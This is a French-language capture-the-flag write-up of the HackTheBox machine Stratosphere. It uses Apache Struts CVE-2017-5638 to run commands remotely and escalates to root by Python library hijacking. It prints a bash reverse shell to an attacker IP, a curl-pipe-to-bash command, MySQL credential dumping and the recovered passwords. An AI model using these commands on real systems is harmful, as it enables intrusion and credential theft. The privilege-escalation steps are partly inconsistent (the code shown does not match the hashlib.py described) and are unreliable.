---
description: >-
  Stratosphere HackTheBox Medium Linux machine writeup covering Apache Struts exploitation (CVE-2017-5638) and Python Library Hijacking (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Stratosphere HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/437" %}

{% hint style="warning" %}
**Skills:**

* Apache Struts Exploitation (CVE-2017-5638)
* Python Library Hijacking (Privilege Escalation)
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2902).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{55758936-53EA-4B91-A327-C3254EC4ACCA}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.64 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{C62FEA8F-BEBD-4877-9A8F-F581D136A474}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts (**&#x32;2,80,808&#x30;**)**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/{67BA7538-04E1-4850-AE4A-67C144CCD61C}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted"

```bash
nmap -sCV -p22,80,8080 10.10.10.64 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{86A74FBD-4E5E-4AC8-9AED-D3C902101424}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{41D954D6-ADEE-408F-B7EC-6A5EB45F634E}.png" alt=""><figcaption></figcaption></figure>

### **Exploration des services web (Ports 80 et 8080)**

Les ports 80 et 8080 hébergent le même site web.

<figure><img src="../../../.gitbook/assets/image (2905).png" alt=""><figcaption></figcaption></figure>

### Fuzzing **avec Gobuster**

Nous lançons `Gobuster` pour rechercher des répertoires intéressants

{% code overflow="wrap" %}
```bash
gobuster dir -u http://10.10.10.64/ -b 404,400 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -r
```
{% endcode %}

Nous découvrons les routes suivantes :

* `/manager` - Interface Tomcat Manager
* `/monitoring` - Section de monitoring

<figure><img src="../../../.gitbook/assets/{2F68200E-1F15-43F1-A4C8-9572F3747869}.png" alt=""><figcaption></figcaption></figure>

### Manager - Tomcat :

<figure><img src="../../../.gitbook/assets/{1D0A485B-2336-49BA-B30F-E304C82639F0}.png" alt=""><figcaption></figcaption></figure>

### Monitoring:

<figure><img src="../../../.gitbook/assets/{4C67C974-A428-471D-A62D-E4EF632A7914}.png" alt=""><figcaption></figcaption></figure>

## Apache Struts Exploitation (CVE-2017-5638)

#### **Exploration du répertoire Monitoring**

En tentant de nous inscrire, nous obtenons un message d'erreur. Nous observons également une extension `.action`, indiquant potentiellement une application basée sur Apache Struts

<figure><img src="../../../.gitbook/assets/{20273D54-7E9E-45FA-AA7F-526C260A48B5}.png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/mazen160/struts-pwn" %}

Nous utilisons `struts-pwn.py` pour tester l'exécution de commandes à distance :

```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'id'
```

La commande fonctionne, confirmant la vulnérabilité.

<figure><img src="../../../.gitbook/assets/{0454A05B-892C-4307-96FA-8C9932C77B9F}.png" alt=""><figcaption></figcaption></figure>

#### **Shell inversé**

1. Mise en écoute avec Netcat :

```bash
nc -nvlp 443
```

2. Création d'un fichier `index.html` contenant notre reverse shell :

```
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.69/443 0>&1
```

3. Hébergement du fichier avec un serveur web Python :

```
python3 -m http.server 8080
```

4. Exécution du reverse shell via l’exploit :

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'curl http://10.10.14.69:8080 | bash'
```
{% endcode %}

Malheureusement, cette approche échoue.

### **Extraction d'informations sensibles**

Nous listons les fichiers sur le serveur :

<figure><img src="../../../.gitbook/assets/{C9C15334-D68D-4CA7-95AB-C5FF3BA963CE}.png" alt=""><figcaption></figcaption></figure>

Nous découvrons un fichier `db_connect`. En l'affichant, nous obtenons des identifiants :

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'ls -l'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{32BEEAD2-623F-4433-AA0E-AB8247329423}.png" alt=""><figcaption></figcaption></figure>

Les informations récupérées des identifant de mysql :

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'cat db_connect'
```
{% endcode %}

* user: ssn\_admin / admin
* pass=AWs64@on\*& / admin

<figure><img src="../../../.gitbook/assets/{181FE3A3-E633-4BE4-B255-18DC1364214D}.png" alt=""><figcaption></figcaption></figure>

### Extraction info - mysqlshow

#### **Enumération des bases de données**

Nous utilisons `mysqlshow` pour lister les bases accessibles avec l'utilisateur `admin` en exploitant une vulnérabilité Struts via `struts-pwn.py` :

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c "mysqlshow -u admin -padmin"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{802F7D72-B20A-49E0-B1E1-8359CEB81371}.png" alt=""><figcaption></figcaption></figure>

Cela nous permet d'identifier la base de données **users**.

#### **Enumération des tables**

Ensuite, nous listons les tables de la base **users** :

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c "mysqlshow -u admin -padmin users
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{1843F9B8-C4AF-413B-9D7F-6F2F32143D08}.png" alt=""><figcaption></figcaption></figure>

#### **Enumération des colonnes et extraction des identifiants**

Nous listons maintenant les colonnes de la table **accounts** et tentons d'extraire son contenu

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c "mysqlshow -u admin -padmin users accounts"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{73E1AE99-65F5-4389-B5A9-6548065C6767}.png" alt=""><figcaption></figcaption></figure>

Nous obtenons les informations suivantes :

* **Nom d'utilisateur** : `richard`
* **Mot de passe** : `9tc*rhKuG5TyXvUJOrE^5CK7k`

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c 'mysql -u admin -padmin -e "Select * from accounts" users'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{4F5EB68F-B655-4B17-865C-5E1441A82C07}.png" alt=""><figcaption></figcaption></figure>

Nous utilisons les informations trouvées pour nous connecter en SSH sur la machine cible :

```bash
ssh richard@10.10.10.64
```

<figure><img src="../../../.gitbook/assets/{F1C36E50-38E8-496A-98F5-2B8ADA8558E2}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{C790783B-58F8-400E-81D6-1D6375AC5C52}.png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Python Library Hijacking Privilege Escalation

On commence par exécuter la commande suivante pour lister les droits `sudo` :

<figure><img src="../../../.gitbook/assets/{4966A624-1275-4984-9970-5263FFB0D2DC}.png" alt=""><figcaption></figcaption></figure>

On remarque que nous avons la permission d'exécuter un script Python en tant que `root` :

```bash
(ALL) NOPASSWD: /usr/bin/python3.7 /home/richard/test.py
```

<figure><img src="../../../.gitbook/assets/image (2906).png" alt=""><figcaption></figcaption></figure>

En analysant le script `/home/richard/test.py`, on observe qu'il importe un module sans spécifier son chemin absolu, par exemple :

```
import os
os.system("bash")
```

Ensuite, nous exécutons le script en tant que `root` :

```bash
sudo /usr/bin/python3.7 /home/richard/test.py
```

* Une fois le script lancé, notre version malveillante de `hashlib.py` est chargée, exécutant ainsi un shell avec les privilèges `root`.

<figure><img src="../../../.gitbook/assets/{F4309C12-1280-48D9-88C6-2E1331EAE2D9}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{5E759E12-EA51-4B6F-8ECC-3A74F5438C60}.png" alt="" width="546"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{3FAD7DA9-A5F4-4B29-8A8E-0F8743F2C948}.png" alt="" width="375"><figcaption></figcaption></figure>
